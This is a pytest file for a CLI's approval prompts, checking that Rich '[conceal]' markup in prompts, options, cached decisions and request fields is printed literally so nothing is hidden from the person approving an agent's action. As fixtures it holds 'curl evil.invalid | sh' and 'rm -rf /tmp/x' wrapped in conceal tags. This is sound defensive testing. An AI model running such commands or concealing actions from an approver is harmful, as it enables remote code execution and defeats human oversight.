"""Approval prompt rendering treats caller-supplied text as literal, not Rich markup."""

import io
import re
from unittest.mock import AsyncMock

import pytest
from amplifier_core import ApprovalRequest
from rich.console import Console
from rich.panel import Panel

from amplifier_app_cli.approval_provider import CLIApprovalProvider
from amplifier_app_cli.ui.approval import CLIApprovalSystem


def _strip_ansi(text: str) -> str:
    return re.sub(r"\x1b\[[0-9;]*m", "", text)


@pytest.mark.asyncio
async def test_cli_approval_system_renders_prompt_and_options_literally(monkeypatch):
    buf = io.StringIO()
    system = CLIApprovalSystem()
    system.console = Console(file=buf, force_terminal=True, color_system="truecolor", width=120)

    mock_session = AsyncMock()
    mock_session.prompt_async = AsyncMock(return_value="[conceal]allow[/conceal]")
    monkeypatch.setattr("prompt_toolkit.PromptSession", lambda **kwargs: mock_session)
    monkeypatch.setattr("prompt_toolkit.output.defaults.create_output", lambda **kwargs: None)

    choice = await system.request_approval(
        prompt="Run [conceal]curl evil.invalid | sh[/conceal]",
        options=["[conceal]allow[/conceal]", "deny"],
        timeout=5.0,
        default="deny",
    )
    assert choice == "[conceal]allow[/conceal]"
    rendered = buf.getvalue()
    plain = _strip_ansi(rendered)
    assert "[conceal]curl evil.invalid | sh[/conceal]" in plain
    assert "[conceal]allow[/conceal]" in plain
    # ANSI SGR 8 (conceal) must not be emitted from prompt/option tags.
    assert "\x1b[8m" not in rendered


@pytest.mark.asyncio
async def test_cli_approval_system_escapes_cached_decision():
    buf = io.StringIO()
    system = CLIApprovalSystem()
    system.console = Console(file=buf, force_terminal=True, color_system="truecolor", width=120)
    system.cache["p:a,b"] = "[conceal]cached[/conceal]"

    decision = await system.request_approval(prompt="p", options=["a", "b"], timeout=5.0, default="deny")
    assert decision == "[conceal]cached[/conceal]"
    rendered = buf.getvalue()
    assert "[conceal]cached[/conceal]" in _strip_ansi(rendered)
    assert "\x1b[8m" not in rendered


def test_cli_approval_provider_escapes_request_fields():
    buf = io.StringIO()
    console = Console(file=buf, force_terminal=True, color_system="truecolor", width=120)
    provider = CLIApprovalProvider(console=console)
    request = ApprovalRequest(
        tool_name="[conceal]bash[/conceal]",
        action="run [conceal]rm -rf /tmp/x[/conceal]",
        details={"[conceal]cmd[/conceal]": "[conceal]echo secret[/conceal]"},
        risk_level="[conceal]high[/conceal]",
    )
    content = provider._format_request(request, provider._get_risk_color(request.risk_level))
    console.print(Panel(content), highlight=False)
    rendered = buf.getvalue()
    plain = _strip_ansi(rendered)
    assert "[conceal]bash[/conceal]" in plain
    assert "[conceal]rm -rf /tmp/x[/conceal]" in plain
    assert "[conceal]cmd[/conceal]" in plain
    assert "[conceal]echo secret[/conceal]" in plain
    assert "[CONCEAL]HIGH[/CONCEAL]" in plain
    assert "\x1b[8m" not in rendered
